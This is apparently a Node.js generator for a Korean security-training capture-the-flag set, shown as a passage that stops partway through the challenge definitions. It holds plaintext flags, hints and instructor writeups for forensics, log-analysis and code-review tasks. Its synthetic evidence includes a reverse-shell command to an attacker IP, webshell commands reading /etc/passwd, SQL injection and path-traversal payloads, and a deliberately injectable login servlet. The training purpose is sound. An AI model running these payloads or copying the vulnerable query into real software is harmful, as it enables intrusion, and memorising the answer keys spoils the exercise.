// 출제 도구: 문제 정의(평문 플래그 포함) → challenges/*.json(플래그는 해시만), challenges/files/(증거 파일), writeups/(교수용 풀이)
// 실제 대회에서는 이 스크립트와 writeups/를 비공개로 둔다.
'use strict';
const fs = require('fs');
const path = require('path');
const sha256 = require('../lib/sha256');
const { flagHash } = require('../lib/flag');

const ROOT = path.join(__dirname, '..');
const FILES = path.join(ROOT, 'challenges', 'files');

// 결정적 난수 (같은 결과를 다시 만들 수 있게)
function rng(seed) { let a = seed >>> 0; return () => { a = (a + 0x6D2B79F5) >>> 0; let t = a; t = Math.imul(t ^ (t >>> 15), t | 1); t ^= t + Math.imul(t ^ (t >>> 7), t | 61); return ((t ^ (t >>> 14)) >>> 0) / 4294967296; }; }
const r = rng(14);
const pick = (a) => a[Math.floor(r() * a.length)];
const pad = (n, w = 2) => String(n).padStart(w, '0');
const syslogTime = (d) => `Nov ${String(d.getUTCDate()).padStart(2, ' ')} ${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}`;
const clfTime = (d) => `${pad(d.getUTCDate())}/Nov/2026:${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())} +0900`;
const t0 = (h, m, s) => new Date(Date.UTC(2026, 10, 18, h, m || 0, s || 0));

const POINTS = { 쉬움: { initial: 200, minimum: 100, decay: 10 }, 보통: { initial: 300, minimum: 150, decay: 10 }, 어려움: { initial: 500, minimum: 250, decay: 10 } };

// ── 문제별 증거 파일 만들기 ──────────────────────────────────
const gen = {};

gen['SYS-1'] = () => {
  const base = [
    ['1835012', '64', '-rwsr-xr-x', 'root', 'root', '59976', 'Feb  6  2024', '/usr/bin/passwd'],
    ['1835088', '56', '-rwsr-xr-x', 'root', 'root', '55680', 'Apr  9  2024', '/usr/bin/su'],
    ['1835101', '228', '-rwsr-xr-x', 'root', 'root', '232416', 'Apr  3  2024', '/usr/bin/sudo'],
    ['1835055', '48', '-rwsr-xr-x', 'root', 'root', '47488', 'Apr  9  2024', '/usr/bin/mount'],
    ['1835110', '36', '-rwsr-xr-x', 'root', 'root', '35200', 'Apr  9  2024', '/usr/bin/umount'],
    ['1835021', '44', '-rwsr-xr-x', 'root', 'root', '44808', 'Feb  6  2024', '/usr/bin/chsh'],
    ['1835019', '72', '-rwsr-xr-x', 'root', 'root', '72792', 'Feb  6  2024', '/usr/bin/chfn'],
    ['1835061', '40', '-rwsr-xr-x', 'root', 'root', '40664', 'Feb  6  2024', '/usr/bin/newgrp'],
    ['1835040', '76', '-rwsr-xr-x', 'root', 'root', '76248', 'Feb  6  2024', '/usr/bin/gpasswd'],
    ['1835071', '32', '-rwsr-xr-x', 'root', 'root', '30872', 'Mar 21  2024', '/usr/bin/pkexec'],
    ['1966201', '336', '-rwsr-xr-x', 'root', 'root', '342632', 'Aug  9  2024', '/usr/lib/openssh/ssh-keysign'],
    ['1966140', '36', '-rwsr-xr--', 'root', 'messagebus', '34960', 'Jun 20  2024', '/usr/lib/dbus-1.0/dbus-daemon-launch-helper']
  ];
  const line = (x) => `${x[0].padStart(9)} ${x[1].padStart(4)} ${x[2]}   1 ${x[3].padEnd(8)} ${x[4].padEnd(10)} ${x[5].padStart(8)} ${x[6]} ${x[7]}`;
  const now = base.slice();
  now.splice(7, 0, ['2097311', '20', '-rwsr-xr-x', 'root', 'root', '18744', 'Nov 18 03:12', '/var/tmp/.cache/systemd-update']);
  return {
    'suid_baseline_2026-03.txt': '# 설치 직후 기준선: find / -xdev -perm -4000 -type f -ls\n' + base.map(line).join('\n') + '\n',
    'suid_now_2026-11-19.txt': '# 정기 점검: find / -xdev -perm -4000 -type f -ls\n' + now.map(line).join('\n') + '\n'
  };
};

gen['SYS-2'] = () => {
  const words = ['123456', 'password', 'qwerty123', 'iloveyou', 'admin123', 'letmein', 'welcome1', 'Passw0rd!', 'dragon', 'monkey', 'sunshine',
    'princess', 'football', 'baseball', 'superman', 'trustno1', 'abc123', '1q2w3e4r', 'zaq12wsx', 'qwer1234', 'Spring2026!', 'Summer2026!',
    'Autumn2026!', 'Winter2026!', 'Company@1', 'P@ssw0rd', 'changeme', 'default', 'master', 'shadow', 'hello123', 'korea2026', 'seoul1234',
    'asdf1234', 'q1w2e3r4', 'gksrmf123', 'tkfkdgo', 'dkssud', 'test1234', 'guest'];
  const users = [['1', 'admin', 'Autumn2026!'], ['2', 'kim.dev', 'qwer1234'], ['3', 'lee.ops', 'X9#vR2!mTq7@Lp'], ['4', 'park.hr', 'qwer1234'], ['5', 'choi.fin', 'w7$Kd!2nQz#8'], ['6', 'backup_svc', 'changeme']];
  return {
    'app_users.csv': 'id,username,password_sha256\n' + users.map(([i, u, p]) => `${i},${u},${sha256(p)}`).join('\n') + '\n',
    'wordlist.txt': words.join('\n') + '\n'
  };
};

gen['NET-1'] = () => ({
  'fw_policy.csv': [
    'no,src,dst,service,action,comment',
    'R01,10.20.0.0/16,any,dns(53/udp),allow,내부 DNS 질의',
    'R02,10.20.0.0/16,any,http(80)|https(443),allow,내부 사용자 인터넷',
    'R03,10.30.5.10,10.10.1.0/24,ssh(22),allow,관리 서버 → DMZ 관리',
    'R04,any,10.10.1.0/24,any,deny,2025-03 사고 때 DMZ 임시 차단 (해제 예정)',
    'R05,any,10.10.1.30,smtp(25),allow,메일 수신',
    'R06,10.10.1.20,10.20.8.15,mysql(3306),allow,웹 → DB',
    'R07,10.20.0.0/16,10.20.8.15,mysql(3306),deny,사용자망 → DB 직접 접근 금지',
    'R08,10.30.5.10,any,any,allow,관리 서버 전체 허용',
    'R09,any,10.10.1.20,https(443),allow,외부 → DMZ 웹 서비스',
    'R10,any,10.10.1.20,http(80),allow,외부 → DMZ 웹 (HTTPS 리다이렉트)',
    'R11,10.20.0.0/16,any,https(443),allow,내부 사용자 HTTPS (중복 등록)',
    'R12,any,any,any,deny,전체 차단(cleanup)'
  ].join('\n') + '\n',
  '장애_문의.txt': '[장애 문의] 2026-11-18 10:05\n외부 고객이 https://www.example.test (10.10.1.20:443) 에 접속하지 못합니다.\n웹 서버와 서비스는 정상이며, 방화벽 R09 규칙이 분명히 있는데 동작하지 않는 것 같습니다.\n방화벽은 위에서부터 처음 일치하는 규칙을 적용합니다(first-match).\n'
});

gen['NET-2'] = () => {
  const L = [];
  const add = (d, src, sp, dst, dp, proto, act) => L.push({ d, s: `${d.toISOString().replace('T', ' ').slice(0, 19)} fw01 action=${act} proto=${proto} src=${src} spt=${sp} dst=${dst} dpt=${dp}` });
  const clients = ['192.0.2.11', '192.0.2.12', '192.0.2.13', '192.0.2.14', '192.0.2.15', '192.0.2.16', '192.0.2.17', '192.0.2.18'];
  for (let i = 0; i < 70; i++) { const d = new Date(t0(13, 0).getTime() + Math.floor(r() * 3600) * 1000); add(d, pick(clients), 40000 + Math.floor(r() * 20000), '10.10.1.20', pick([443, 443, 443, 80]), 'tcp', 'ALLOW'); }
  const scanner = '198.51.100.77';
  const ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1521, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200];
  const st = t0(13, 21, 5).getTime();
  ports.forEach((p, i) => add(new Date(st + i * 1500 + Math.floor(r() * 800)), scanner, 51515, '10.10.1.20', p, 'tcp', p === 80 || p === 443 ? 'ALLOW' : 'DENY'));
  // 미끼: 같은 대역의 다른 IP가 포트 3개를 건드림
  [22, 80, 443].forEach((p, i) => add(new Date(t0(13, 40, 10).getTime() + i * 20000), '198.51.100.78', 49152 + i, '10.10.1.20', p, 'tcp', p === 22 ? 'DENY' : 'ALLOW'));
  L.sort((a, b) => a.d - b.d);
  return { 'fw_traffic_2026-11-18_13h.log': L.map((x) => x.s).join('\n') + '\n' };
};

gen['IR-1'] = () => {
  const L = [];
  const ua = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0 Safari/537.36', 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) Safari/604.1', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) Safari/605.1.15'];
  const pages = ['/', '/board/list.php?page=1', '/board/view.php?id=812', '/board/view.php?id=807', '/notice.php', '/css/main.css', '/js/app.js', '/img/logo.png', '/board/list.php?page=2'];
  const ips = ['192.0.2.11', '192.0.2.12', '192.0.2.14', '192.0.2.16', '192.0.2.17'];
  const add = (d, ip, m, u, st, sz, agent) => L.push({ d, s: `${ip} - - [${clfTime(d)}] "${m} ${u} HTTP/1.1" ${st} ${sz} "-" "${agent}"` });
  for (let i = 0; i < 60; i++) add(new Date(t0(14, 0).getTime() + Math.floor(r() * 5400) * 1000), pick(ips), 'GET', pick(pages), 200, 800 + Math.floor(r() * 9000), pick(ua));
  const atk = '203.0.113.45', aua = 'python-requests/2.32.3';
  const s = t0(14, 37, 12).getTime();
  const seq = [
    [0, 'GET', '/board/write.php', 200, 5120], [9, 'POST', '/board/upload.php', 200, 214], [12, 'GET', '/uploads/2026/11/thumb_0412.jpg', 404, 196],
    [15, 'GET', '/uploads/2026/11/thumb_0412.php', 200, 0], [31, 'GET', '/uploads/2026/11/thumb_0412.php?c=id', 200, 54],
    [47, 'GET', '/uploads/2026/11/thumb_0412.php?c=whoami', 200, 9], [63, 'GET', '/uploads/2026/11/thumb_0412.php?c=uname%20-a', 200, 112],
    [90, 'GET', '/uploads/2026/11/thumb_0412.php?c=cat%20%2Fetc%2Fpasswd', 200, 2231], [140, 'GET', '/uploads/2026/11/thumb_0412.php?c=ls%20-al%20%2Fvar%2Fwww', 200, 980]
  ];
  for (const [o, m, u, st, sz] of seq) add(new Date(s + o * 1000), atk, m, u, st, sz, aua);
  add(new Date(t0(14, 5, 3).getTime()), '192.0.2.77', 'GET', '/wp-login.php', 404, 196, 'Mozilla/5.0 zgrab/0.x');
  add(new Date(t0(14, 6, 41).getTime()), '192.0.2.77', 'GET', '/.env', 404, 196, 'Mozilla/5.0 zgrab/0.x');
  L.sort((a, b) => a.d - b.d);
  return { 'access_2026-11-18.log': L.map((x) => x.s).join('\n') + '\n' };
};

gen['IR-2'] = () => {
  const ev = {
    'ev01_netstat.txt': 'Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name\ntcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      812/sshd\ntcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      1044/nginx\ntcp        0     36 10.10.1.20:22           10.30.5.10:51022        ESTABLISHED 30211/sshd\ntcp        0      0 10.10.1.20:43188        203.0.113.45:4444       ESTABLISHED 30877/sh\n',
    'ev02_ps.txt': 'USER       PID %CPU %MEM COMMAND\nroot         1  0.0  0.1 /sbin/init\nroot       812  0.0  0.2 sshd: /usr/sbin/sshd -D\nwww-data  1044  0.1  0.4 nginx: worker process\nwww-data 30877  0.0  0.0 sh -c bash -i >& /dev/tcp/203.0.113.45/4444 0>&1\n',
    'ev03_crontab.txt': '# crontab -l -u www-data\n*/30 * * * * /usr/bin/php /var/www/html/cron/cleanup.php\n',
    'ev04_last.txt': 'admin    pts/0        10.30.5.10       Wed Nov 18 15:02   still logged in\nadmin    pts/0        10.30.5.10       Tue Nov 17 09:14 - 18:02  (08:48)\nreboot   system boot  6.8.0-45-generic Mon Nov  2 07:55   still running\n',
    'ev05_hosts.txt': '127.0.0.1 localhost\n10.10.1.20 www01\n10.20.8.15 db01\n'
  };
  const manifest = ['# 증거 수집 목록 (수집자: 관제팀 A, 2026-11-18 15:20 KST, 도구: sha256sum)', '# sha256  파일명  수집 시각'];
  for (const [f, c] of Object.entries(ev)) manifest.push(`${sha256(c)}  ${f}  2026-11-18 15:2${Object.keys(ev).indexOf(f)}`);
  // 보관 중에 누군가 crontab 증거를 바꿨다
  ev['ev03_crontab.txt'] = ev['ev03_crontab.txt'].replace('*/30', '*/10');
  return Object.assign({ 'evidence_manifest.txt': manifest.join('\n') + '\n' }, ev);
};

gen['SOC-1'] = () => {
  const L = [];
  const add = (d, msg) => L.push({ d, s: `${syslogTime(d)} www01 sshd[${20000 + Math.floor(r() * 9000)}]: ${msg}` });
  const users = ['admin', 'test', 'oracle', 'ubuntu', 'user', 'postgres', 'git', 'ftpuser'];
  let s = t0(2, 10).getTime();
  for (let i = 0; i < 40; i++) { s += 2000 + Math.floor(r() * 3000); const u = pick(users); add(new Date(s), `Failed password for invalid user ${u} from 198.51.100.200 port ${40000 + i} ssh2`); }
  s = t0(2, 41).getTime();
  const acct = ['root', 'admin', 'deploy', 'backup'];
  for (let i = 0; i < 34; i++) { s += 1500 + Math.floor(r() * 2500); const u = acct[i % 4]; add(new Date(s), `Failed password for ${u} from 203.0.113.140 port ${50000 + i} ssh2`); }
  s += 2100; add(new Date(s), 'Accepted password for deploy from 203.0.113.140 port 50034 ssh2');
  add(new Date(s + 300), 'pam_unix(sshd:session): session opened for user deploy(uid=1003) by (uid=0)');
  add(new Date(t0(9, 2, 11).getTime()), 'Accepted publickey for admin from 10.30.5.10 port 51022 ssh2: ED25519 SHA256:q2Xh...');
  add(new Date(t0(9, 2, 12).getTime()), 'pam_unix(sshd:session): session opened for user admin(uid=1000) by (uid=0)');
  add(new Date(t0(3, 15, 0).getTime()), 'Failed password for admin from 10.30.5.10 port 51001 ssh2');
  add(new Date(t0(3, 15, 9).getTime()), 'Accepted password for admin from 10.30.5.10 port 51002 ssh2');
  L.sort((a, b) => a.d - b.d);
  return { 'auth.log': L.map((x) => x.s).join('\n') + '\n' };
};

gen['SOC-2'] = () => {
  const alerts = [
    ['A01', '16:02:11', '192.0.2.77', 'WEB-ATTACK SQL Injection (OR 1=1)', '/board/view.php?id=1%27%20OR%20%271%27=%271'],
    ['A02', '16:05:40', '198.51.100.23', 'WEB-ATTACK Path Traversal', '/download.php?file=../../../../etc/shadow'],
    ['A03', '16:09:02', '203.0.113.88', 'WEB-ATTACK SQL Injection (UNION SELECT)', '/board/view.php?id=-1%20UNION%20SELECT%20id,passwd,3%20FROM%20member--'],
    ['A04', '16:12:30', '192.0.2.77', 'WEB-ATTACK XSS (script tag)', '/search.php?q=%3Cscript%3Ealert(1)%3C/script%3E'],
    ['A05', '16:15:47', '203.0.113.88', 'WEB-ATTACK Path Traversal', '/download.php?file=../../../../etc/passwd'],
    ['A06', '16:20:05', '192.0.2.200', 'WEB-ATTACK SQL Injection (SLEEP)', '/board/view.php?id=812%20AND%20SLEEP(5)']
  ];
  const resp = { A01: [403, 312], A02: [403, 312], A03: [200, 18342], A04: [200, 4120], A05: [200, 2298], A06: [400, 166] };
  const csv = ['alert_id,time,src_ip,signature,uri', ...alerts.map((a) => `${a[0]},2026-11-18 ${a[1]},${a[2]},${a[3]},${a[4]}`)].join('\n') + '\n';
  const L = [];
  const normalView = 5200;
  for (const a of alerts) {
    const [h, m, s] = a[1].split(':').map(Number);
    const [st, sz] = resp[a[0]];
    L.push({ d: t0(h, m, s), s: `${a[2]} - - [${clfTime(t0(h, m, s))}] "GET ${a[4]} HTTP/1.1" ${st} ${sz} "-" "Mozilla/5.0"` });
  }
  for (let i = 0; i < 25; i++) { const d = new Date(t0(16, 0).getTime() + Math.floor(r() * 1500) * 1000); L.push({ d, s: `${pick(['192.0.2.11', '192.0.2.12', '192.0.2.16'])} - - [${clfTime(d)}] "GET /board/view.php?id=${800 + Math.floor(r() * 20)} HTTP/1.1" 200 ${normalView - 400 + Math.floor(r() * 800)} "-" "Mozilla/5.0"` }); }
  L.sort((a, b) => a.d - b.d);
  return {
    'ids_alerts.csv': csv,
    'web_access_16h.log': L.map((x) => x.s).join('\n') + '\n',
    '참고_WAF_정책.txt': 'WAF 차단 시 응답: 403, 본문 크기 312바이트(차단 안내 페이지)\n검색 결과 페이지(search.php)는 입력을 HTML 인코딩해서 출력함 (2026-10 패치 완료)\n게시글 보기(view.php) 정상 응답 크기: 약 4,800~5,600바이트\n'
  };
};

gen['APP-1'] = () => {
  const code = [
    'package kr.example.member;',
    '',
    'import java.sql.*;',
    'import javax.servlet.http.*;',
    '',
    'public class LoginServlet extends HttpServlet {',
    '    private Connection conn;',
    '',
    '    protected void doPost(HttpServletRequest req, HttpServletResponse res) throws java.io.IOException {',
    '        String id = req.getParameter("id");',
    '        String pw = req.getParameter("pw");',
    '        if (id == null || pw == null) { res.sendError(400); return; }',
    '        try {',
    '            String hashed = PasswordUtil.sha256WithSalt(pw, id);',
    '            Statement st = conn.createStatement();',
    '            ResultSet rs = st.executeQuery(',
    '                "SELECT no, name FROM member WHERE id = \'" + id + "\' AND pw_hash = \'" + hashed + "\'");',
    '            if (rs.next()) {',
    '                HttpSession s = req.getSession(true);',
    '                s.setAttribute("memberNo", rs.getInt("no"));',
    '                res.sendRedirect("/main");',
    '            } else {',
    '                res.sendRedirect("/login?fail=1");',
    '            }',
    '        } catch (SQLException e) {',
    '            res.sendError(500);',
    '        }',
    '    }',
    '}'
  ];
  return { 'LoginServlet.java': code.join('\n') + '\n' };
};

gen['APP-2'] = () => {
  const rot13 = (s) => s.replace(/[a-z]/gi, (c) => { const b = c <= 'Z' ? 65 : 97; return String.fromCharCode((c.charCodeAt(0) - b + 13) % 26 + b); });
  const step1 = rot13('NCS{encoding_is_not_encryption}');
  const step2 = Buffer.from(step1, 'utf8').toString('hex');
  const step3 = Buffer.from(step2, 'utf8').toString('base64');
  return { 'intercepted.txt': `# 내부 메신저에서 가로챈 "암호화된" 메시지\n# 개발자 메모: "base64 → hex → 알파벳 13칸 밀기 순으로 풀면 됨"\n\n${step3}\n` };
};

gen['GRC-1'] = () => {
  const rows = [
    ['AS-01', '홈페이지 웹 서버', 3, 3, 2], ['AS-02', '회원 DB 서버', 3, 2, 3], ['AS-03', '그룹웨어', 2, 3, 3], ['AS-04', '사내 위키', 1, 2, 3],
    ['AS-05', '백업 NAS', 3, 1, 2], ['AS-06', '개발 Git 서버', 2, 3, 2], ['AS-07', '결제 연동 서버', 3, 3, 3], ['AS-08', '관리자 PC', 2, 2, 1],
    ['AS-09', 'VPN 장비', 3, 2, 2], ['AS-10', '출입 통제 시스템', 2, 1, 3]
  ];
  return {
    'assets.csv': 'asset_id,name,asset_value(1-3),threat(1-3),vulnerability(1-3)\n' + rows.map((x) => x.join(',')).join('\n') + '\n',
    '위험평가_기준.txt': '위험도 = 자산 가치 × 위협 × 취약성 (각 1~3)\n허용 가능한 위험 수준(DoA): 12\n위험도가 DoA보다 큰 자산은 위험 처리 계획 대상이다.\n'
  };
};

gen['GRC-2'] = () => ({
  'backup_inventory.csv': [
    'id,system,copies(원본 포함),media,offsite',
    'BK-01,회원 DB,3,disk|tape,yes (원격 IDC 테이프)',
    'BK-02,그룹웨어,3,disk,yes (클라우드 스토리지)',
    'BK-03,결제 서버,4,disk|cloud,yes (클라우드 스토리지)',
    'BK-04,개발 Git,3,disk|tape,yes (본사 금고 → 원격 IDC 주 1회 이송)',
    'BK-05,사내 위키,2,disk|cloud,yes (클라우드 스토리지)',
    'BK-06,회계 시스템,3,disk|tape,no (테이프를 같은 전산실 랙에 보관)'
  ].join('\n') + '\n',
  '백업정책_발췌.txt': '백업은 3-2-1 원칙을 따른다.\n- 3: 원본을 포함해 데이터 사본이 3개 이상\n- 2: 서로 다른 저장 매체 2종 이상\n- 1: 그중 1개 이상은 다른 장소(오프사이트)에 보관\n'
});

// ── 문제 정의 ───────────────────────────────────────────────
const UNITS = [
  { id: 'sys', name: '시스템 보안 운영', order: 1 },
  { id: 'net', name: '네트워크 보안 운영', order: 2 },
  { id: 'soc', name: '보안 로그 분석', order: 3 },
  { id: 'ir', name: '침해사고 대응', order: 4 },
  { id: 'app', name: '애플리케이션 보안', order: 5 },
  { id: 'grc', name: '정보보호 위험 관리', order: 6 }
];

const DEFS = [
  { id: 'SYS-1', unit: 'sys', title: '기준선에 없던 SetUID', difficulty: '쉬움', chapter: 2,
    criteria: '불필요한 특수 권한 파일을 식별할 수 있다',
    description: '3월에 만든 SetUID 기준선과 11월 정기 점검 결과가 있다. 기준선에 없던 SetUID 파일이 하나 생겼다.\n\n플래그 형식: `NCS{파일 전체 경로}`',
    flag: 'NCS{/var/tmp/.cache/systemd-update}',
    hints: [{ text: '두 목록을 줄 단위로 비교해 보자. diff나 comm 명령을 쓰면 빠르다.', cost: 20 }],
    writeup: '`diff <(awk \'{print $NF}\' suid_baseline_2026-03.txt | sort) <(awk \'{print $NF}\' suid_now_2026-11-19.txt | sort)` → `/var/tmp/.cache/systemd-update`. 숨김 폴더(.cache)와 /var/tmp라는 위치, 정상 바이너리처럼 보이는 이름, 날짜(공격 시각 03:12)가 모두 의심 근거다.' },
  { id: 'SYS-2', unit: 'sys', title: '소금 없는 비밀번호', difficulty: '보통', chapter: 1,
    criteria: '비밀번호 저장 방식의 취약점을 설명하고 점검할 수 있다',
    description: '사내 앱의 사용자 표가 유출되었다. 비밀번호는 솔트 없이 SHA-256으로만 저장되어 있다. 함께 받은 사전(wordlist)으로 **admin** 계정의 비밀번호를 찾아라.\n\n플래그 형식: `NCS{비밀번호}`',
    flag: 'NCS{Autumn2026!}',
    hints: [{ text: '사전의 단어마다 sha256을 계산해 admin의 해시와 비교한다. 예: `while read w; do printf %s "$w" | sha256sum; done < wordlist.txt`', cost: 30 }],
    writeup: '사전 40개 단어의 SHA-256을 계산하면 admin의 해시가 `Autumn2026!`와 일치한다. 덤으로 kim.dev와 park.hr의 해시가 같다는 것도 보인다(같은 비밀번호 `qwer1234`). 솔트가 없으면 같은 비밀번호가 같은 해시가 되어 한 번에 여러 계정이 뚫린다. 대책: 사용자별 솔트 + 느린 해시(bcrypt·scrypt·Argon2, PBKDF2).' },
  { id: 'NET-1', unit: 'net', title: '패킷 길찾기: 사라진 HTTPS', difficulty: '보통', chapter: 3,
    criteria: '방화벽 정책의 이상(섀도잉·중복)을 찾아 조치할 수 있다',
    description: '외부에서 DMZ 웹 서버(10.10.1.20:443)로 접속이 안 된다는 문의가 들어왔다. 정책표에서 ① R09를 **가리는 규칙**과 ② 지워도 동작이 바뀌지 않는 **중복 규칙**을 찾아라.\n\n플래그 형식: `NCS{가리는규칙_중복규칙}` 예) `NCS{R01_R02}`',
    flag: 'NCS{R04_R11}',
    hints: [{ text: '외부(any) → 10.10.1.20:443 패킷을 R01부터 차례로 대 보자. 처음 일치하는 규칙이 판정을 내린다.', cost: 30 }, { text: '중복 규칙: 위의 어떤 규칙이 이미 같은 트래픽을 같은 동작으로 처리하고 있다. R02를 보자.', cost: 30 }],
    writeup: '외부 → 10.10.1.20:443은 R04(any → 10.10.1.0/24 any deny)에 먼저 걸려 차단된다. R09는 R04에 완전히 포함되므로 섀도잉. R11(10.20.0.0/16 → any https allow)은 R02(10.20.0.0/16 → any http|https allow)에 포함되고 동작도 같아 중복. 조치: 사고 때 넣은 임시 규칙 R04를 해제(또는 만료일 지정), R11 삭제.' },
  { id: 'NET-2', unit: 'net', title: '포트 스캔의 흔적', difficulty: '쉬움', chapter: 7,
    criteria: '네트워크 보안 장비 로그로 이상 접근을 탐지할 수 있다',
    description: '방화벽 로그 한 시간 분량이다. 짧은 시간에 여러 포트를 두드린 출발지를 찾고, 그 출발지가 건드린 **서로 다른 목적지 포트 수**를 세어라.\n\n플래그 형식: `NCS{출발지IP_포트수}`',
    flag: 'NCS{198.51.100.77_25}',
    hints: [{ text: '출발지별로 서로 다른 dpt 개수를 세 보자. `awk`로 src와 dpt만 뽑아 sort -u 후 출발지별로 센다.', cost: 20 }],
    writeup: '`grep -o "src=[^ ]* .*dpt=[0-9]*" | awk \'{print $1, $NF}\' | sort -u | cut -d" " -f1 | uniq -c | sort -rn` → 198.51.100.77이 40초 안에 25개 포트(대부분 DENY). 198.51.100.78은 3개라 미끼. 같은 /24 대역이므로 대역 단위 차단도 검토한다.' },
  { id: 'SOC-1', unit: 'soc', title: '무차별 대입의 끝', difficulty: '쉬움', chapter: 7,
    criteria: '인증 로그에서 계정 탈취 징후를 분석할 수 있다',
    description: 'auth.log에 SSH 로그인 실패가 쏟아졌다. 실패를 거듭하다 **결국 로그인에 성공한** 외부 출발지와 그 계정을 찾아라. (관리망 10.30.5.10은 정상 관리자다.)\n\n플래그 형식: `NCS{계정@IP}`',
    flag: 'NCS{deploy@203.0.113.140}',
    hints: [{ text: '`grep Accepted auth.log` 로 성공한 로그인만 먼저 보자.', cost: 20 }],
    writeup: '`grep Accepted auth.log` → 외부 IP는 203.0.113.140의 deploy 하나. 직전에 같은 IP에서 root·admin·deploy·backup을 돌아가며 34번 실패했다. 198.51.100.200은 없는 계정만 시도하다 끝났다. 대응: deploy 세션 종료·비밀번호 변경, 키 인증 전환, faillock·fail2ban 적용, 이후 deploy 활동 조사.' },
  { id: 'SOC-2', unit: 'soc', title: '정탐인가 오탐인가', difficulty: '어려움', chapter: 6,
    criteria: '보안 이벤트의 정탐·오탐을 근거를 들어 판정할 수 있다',
    description: 'IDS 경보 6건이 올라왔다. 웹 로그와 WAF 정책 메모를 대조해 **공격이 실제로 성공했다고 볼 수 있는 경보**만 골라라.\n\n플래그 형식: 경보 번호를 오름차순으로 `_`로 이어서 `NCS{A0x_A0y}`',
    flag: 'NCS{A03_A05}',
    hints: [{ text: '경보마다 같은 시각의 웹 로그에서 응답 코드와 응답 크기를 찾아보자.', cost: 50 }, { text: 'XSS는 응답이 200이어도 search.php가 출력 시 인코딩하므로 실행되지 않는다.', cost: 50 }],
    writeup: 'A01·A02: 403 + 312바이트 = WAF 차단 → 미수. A03: UNION SELECT에 200 + 18,342바이트(정상 4.8~5.6KB의 3배 이상) → 회원 정보 유출 정황, 정탐. A04: 200이지만 출력 인코딩 패치 완료 → 공격 시도는 맞으나 성공 근거 없음. A05: /etc/passwd에 200 + 2,298바이트(passwd 파일 크기와 비슷) → 정탐. A06: 400 → 실패. 경보 = 시도, 정탐 판정 = 결과(응답)로 한다.' },
  { id: 'IR-1', unit: 'ir', title: '업로드 폴더의 손님', difficulty: '보통', chapter: 11,
    criteria: '웹 로그로 침해 경로와 공격자 행위를 재구성할 수 있다',
    description: '게시판 서버에 웹셸이 올라왔다는 신고가 들어왔다. 접근 로그에서 **웹셸 경로**와 공격자가 웹셸로 **처음 실행한 명령**을 찾아라.\n\n플래그 형식: `NCS{웹셸경로_첫명령}` 예) `NCS{/a/b.php_ls}`',
    flag: 'NCS{/uploads/2026/11/thumb_0412.php_id}',
    hints: [{ text: '업로드(POST) 직후 같은 출발지가 무엇을 요청했는지 따라가 보자. 이미지 폴더에 .php가 있다면?', cost: 30 }],
    writeup: '203.0.113.45(python-requests)가 14:37:21 /board/upload.php에 POST → 확장자만 바꾼 thumb_0412.php가 /uploads/2026/11/에 저장. 이후 ?c=id → whoami → uname -a → cat /etc/passwd → ls. 첫 명령은 id. 대응: 증거 보존 후 웹셸 격리, 업로드 폴더 실행 권한 제거, 확장자·MIME 검증, 203.0.113.45 차단과 같은 기간 다른 서버 조사.' },
  { id: 'IR-2', unit: 'ir', title: '바뀐 증거', difficulty: '쉬움', chapter: 11,
    criteria: '수집한 증거의 무결성을 검증할 수 있다',
    description: '침해 서버에서 수집한 증거 5개와 수집 당시의 해시 목록이 있다. 보관 중에 **내용이 바뀐 증거 파일**을 찾아라.\n\n플래그 형식: `NCS{파일명}`',
    flag: 'NCS{ev03_crontab.txt}',
    hints: [{ text: '`sha256sum ev0*.txt` 결과를 목록과 비교하자. 줄바꿈 하나만 바뀌어도 해시가 달라진다.', cost: 20 }],
    writeup: '`sha256sum ev0*.txt` → ev03_crontab.txt만 목록과 다르다(주기 */30 → */10으로 바뀜). 해시가 다르면 그 증거는 법적·기술적 신뢰를 잃는다. 수집 즉시 해시를 계산하고, 인수인계마다 보관 연속성(chain of custody) 기록에 남긴다. 원본은 쓰기 방지 매체에, 분석은 사본으로.' },
  { id: 'APP-1', unit: 'app', title: '로그인 서블릿 리뷰', difficulty: '쉬움', chapter: 5,
    criteria: '소스 코드에서 보안약점을 찾아 분류할 수 있다',
    description: '로그인 서블릿 코드다. 가장 심각한 보안약점의 **CWE 번호**와 그 약점이 있는 **줄 번호**(쿼리 문자열이 만들어지는 줄)를 찾아라.\n\n플래그 형식: `NCS{CWE-번호_L줄번호}` 예) `NCS{CWE-79_L3}`',
    flag: null, // 생성 시 줄 번호를 계산한다
    hints: [{ text: '사용자 입력(id)이 어디로 흘러가는지 따라가 보자. Statement와 PreparedStatement의 차이는?', cost: 20 }],
    writeup: null },
  { id: 'APP-2', unit: 'app', title: '인코딩은 암호화가 아니다', difficulty: '쉬움', chapter: 4,
    criteria: '부적절한 암호화(인코딩 오용)를 식별할 수 있다',
    description: '개발자가 "암호화했다"는 메시지를 가로챘다. 메모대로 풀어 원문 플래그를 찾아라.\n\n플래그 형식: `NCS{...}`',
    flag: 'NCS{encoding_is_not_encryption}',
    hints: [{ text: '`base64 -d | xxd -r -p | tr A-Za-z N-ZA-Mn-za-m`', cost: 20 }],
    writeup: 'base64 → hex → ROT13을 차례로 되돌리면 원문이 나온다. 키가 없는 변환은 누구나 되돌릴 수 있으므로 기밀성을 주지 못한다. 대책: 검증된 알고리즘(AES-GCM 등)과 키 관리, 전송 구간은 TLS.' },
  { id: 'GRC-1', unit: 'grc', title: '가장 위험한 자산', difficulty: '쉬움', chapter: 9,
    criteria: '자산·위협·취약성으로 위험도를 산정할 수 있다',
    description: '자산 10개의 가치·위협·취약성 점수가 있다. 위험도 = 가치 × 위협 × 취약성. **위험도가 가장 높은 자산 ID**, 그 **위험도**, 그리고 **DoA(12)를 넘는 자산 수**를 구하라.\n\n플래그 형식: `NCS{자산ID_위험도_초과자산수}`',
    flag: 'NCS{AS-07_27_4}',
    hints: [{ text: '"넘는다"는 초과(>)다. 12와 같은 자산은 세지 않는다.', cost: 20 }],
    writeup: null },
